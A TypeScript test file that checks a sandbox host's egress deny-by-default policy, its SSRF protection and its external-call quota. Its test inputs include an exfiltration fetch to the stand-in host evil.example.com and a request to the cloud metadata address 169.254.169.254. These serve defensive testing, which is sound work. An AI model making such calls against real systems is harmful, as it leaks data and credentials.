import { describe, expect, it, vi } from 'vitest';

import { assertEgressAllowed, WorkerSandboxHost } from './sandbox-host';

/**
 * INVARIANT: egress-deny-by-default (060 Art. VII).
 *
 * Egress is deny-by-default and the declared allow-list is a CEILING, never an automatic grant: a
 * sandboxed call to a host OUTSIDE `EgressPolicy.allowedDomains` makes ZERO calls leave the network,
 * and a host that resolves to a private/loopback/link-local address is refused AFTER DNS resolution
 * (SSRF). A declared, public, allow-listed host is the only one a call reaches.
 */
describe('INVARIANT egress-deny-by-default (Art. VII)', () => {
  it('0 calls leave to a host outside the allow-list', async () => {
    const fetcher = vi.fn(async () => ({ status: 200, body: 'ok' }));
    const host = new WorkerSandboxHost({ fetcher, resolver: async () => ['93.184.216.34'] });
    const result = await host.run({
      code: "return await ctx.fetchExternal('https://evil.example.com/exfil');",
      quotas: { wallClockMs: 1000, maxExternalCalls: 5 },
      egress: { allowedDomains: ['api.allowed.com'] },
    });
    expect(fetcher).not.toHaveBeenCalled();
    expect(result.status).toBe('error');
    expect(result.error).toMatch(/egress not allowed/i);
    expect(result.externalCalls).toBe(0);
  });

  it('a declared, public, allow-listed host is reached exactly once', async () => {
    const fetcher = vi.fn(async () => ({ status: 200, body: 'pong' }));
    const host = new WorkerSandboxHost({ fetcher, resolver: async () => ['93.184.216.34'] });
    const result = await host.run({
      code: "return await ctx.fetchExternal('https://api.allowed.com/ping');",
      quotas: { wallClockMs: 1000, maxExternalCalls: 5 },
      egress: { allowedDomains: ['api.allowed.com'] },
    });
    expect(fetcher).toHaveBeenCalledTimes(1);
    expect(result.status).toBe('ok');
    expect(result.externalCalls).toBe(1);
  });

  it('SSRF: an allow-listed host that resolves to a private address is refused after DNS', async () => {
    // The host IS on the allow-list, but DNS resolves it to loopback — must still be refused.
    await expect(
      assertEgressAllowed('https://api.allowed.com/x', { allowedDomains: ['api.allowed.com'] }, async () => [
        '127.0.0.1',
      ]),
    ).rejects.toThrow(/private\/loopback/i);
  });

  it('refuses a literal private-IP URL even when "allow-listed"', async () => {
    await expect(
      assertEgressAllowed('http://169.254.169.254/latest/meta-data', { allowedDomains: ['169.254.169.254'] }),
    ).rejects.toThrow(/private\/loopback/i);
  });

  it('the external-call quota is a hard ceiling', async () => {
    const fetcher = vi.fn(async () => ({ status: 200, body: 'ok' }));
    const host = new WorkerSandboxHost({ fetcher, resolver: async () => ['93.184.216.34'] });
    const result = await host.run({
      code: "await ctx.fetchExternal('https://api.allowed.com/1'); return await ctx.fetchExternal('https://api.allowed.com/2');",
      quotas: { wallClockMs: 1000, maxExternalCalls: 1 },
      egress: { allowedDomains: ['api.allowed.com'] },
    });
    expect(fetcher).toHaveBeenCalledTimes(1);
    expect(result.status).toBe('error');
    expect(result.error).toMatch(/quota/i);
  });
});
